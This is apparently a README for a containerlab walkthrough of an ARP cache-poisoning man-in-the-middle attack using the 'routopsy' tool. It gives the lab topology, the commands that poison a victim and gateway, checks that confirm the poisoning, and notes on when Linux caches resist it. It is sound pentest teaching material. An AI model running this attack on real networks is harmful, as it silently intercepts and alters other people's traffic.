# ARP MITM walkthrough

An on-path (man-in-the-middle) attack using ARP cache poisoning, driven by
`routopsy --arp-mitm`. The point here is not the poisoning itself (every ARP
tool does that) but that the intercepted conversation is fed into routopsy's
**network-visibility report** -- the same "what can I now see?" output the L3
routing attacks produce.

## Topology

```
  victim 192.168.60.10 ---+
                          |          gateway 192.168.60.1 / 192.168.70.1
  attacker 192.168.60.66 -+--[ sw ]--- gw (ip_forward) ---- server 192.168.70.10
    (routopsy)            |
                       L2 segment 192.168.60.0/24
```

`sw` is a plain Linux bridge; `gw` routes between the `192.168.60.0/24` segment
and the `192.168.70.0/24` net behind it and has `ip_forward=1`; `server` lives
behind the gateway. The attacker is just another host on the segment.

## Run it

```bash
# Build the routopsy image once (the attacker node uses it):
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit

./deploy.sh

# (optional) give the victim something to talk to, so the report has a peer:
sudo docker exec -d clab-routopsyarp-victim ping -i1 192.168.70.10

# The attack + report, from the attacker:
sudo docker exec clab-routopsyarp-attacker \
  routopsy --arp-mitm --arp-victim 192.168.60.10 --arp-gateway 192.168.60.1 \
           --interface eth1 --scan-timeout 20 --report /tmp/arp-report.html

sudo docker cp clab-routopsyarp-attacker:/tmp/arp-report.html ./arp-report.html
./destroy.sh
```

## What proves it worked

Compare the victim's (and gateway's) ARP entry for the far end before and after:

```bash
sudo docker exec clab-routopsyarp-attacker cat /sys/class/net/eth1/address   # attacker MAC
sudo docker exec clab-routopsyarp-victim ip neigh show 192.168.60.1          # -> attacker MAC while poisoned
sudo docker exec clab-routopsyarp-gw     ip neigh show 192.168.60.10         # -> attacker MAC while poisoned
```

Both entries point at the attacker's MAC during the attack, and both heal back
to the real MACs after it exits (routopsy re-announces the true mappings). The
report's **Reachable** column lists the server (`192.168.70.10`) -- a host the
attacker could not see before but now sits in the path of.

## A real ARP-poisoning nuance (worth understanding)

routopsy poisons each side with both an ARP **reply** (`is-at`) and an ARP
**request** with a spoofed sender. The reply creates the entry when the target
has none; the request merge-updates an entry the target already holds. But the
Linux neighbour cache will **not** override an entry that is actively
`REACHABLE` and being confirmed by live traffic (without `arp_accept=1`). So:

* If the victim is *hammering* the gateway (e.g. `ping -i1` the whole time),
  its entry stays locked to the real gateway and only the **gateway side**
  flips -- you still intercept the **return** path (server -> victim), which is
  plenty for a pentest (you see and can alter responses).
* In the normal case -- the victim's entry is idle/stale when the poison starts
  -- **both** directions flip and you get a full-duplex MITM.

This is inherent to ARP spoofing, not a routopsy limitation; continuous
poisoning catches the entry once it ages out of the confirmed state.

> ARP MITM silently intercepts another host's traffic. Only run it on networks
> you are authorised to test.
